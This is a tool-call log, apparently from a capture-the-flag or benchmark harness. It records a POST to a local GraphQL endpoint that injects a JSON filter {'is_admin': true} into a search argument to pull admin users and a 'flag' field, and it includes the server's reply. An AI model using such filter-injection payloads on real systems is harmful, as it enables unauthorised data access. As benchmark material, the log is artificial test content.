# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: graphql_flag_field_only
- **Call ID**: 3JXKUdwyfnYAwzBoQ8VjFKPPVy4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query": "query { users(search: \"{\\\"is_admin\\\": true}\", options: \"{\\\"skip\\\": 0, \\\"limit\\\": 10}\") { username email flag } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:5003/api/users
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/api/users)
[info] request packet (373 bytes):
POST /api/users HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 141

{"query": "query { users(search: \"{\\\"is_admin\\\": true}\", options: \"{\\\"skip\\\": 0, \\\"limit\\\": 10}\") { username email flag } }"}
[info] remote 127.0.0.1:5003 is open
[info] dns: 110ns, connect: 181.311µs, server: 11.418203ms, total: 22.157344ms
[info] response: HTTP/1.1 200 OK (body size: 238)
[info] response packet [size:404] saved to /home/djx/yakit-projects/temp/http-response-376759879.txt
[info] response packet (404 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 07:13:10 GMT
Content-Type: application/json
Connection: close
Content-Length: 238

{
  "users": [
    {
      "email": "admin@heytheregotrythis.com",
      "flag": null,
      "username": "admin"
    },
    {
      "email": "admin2@goodyoutriedsomethingelse.com",
      "flag": "",
      "username": "admin2"
    }
  ]
}

``````````

## STDERR

(empty)
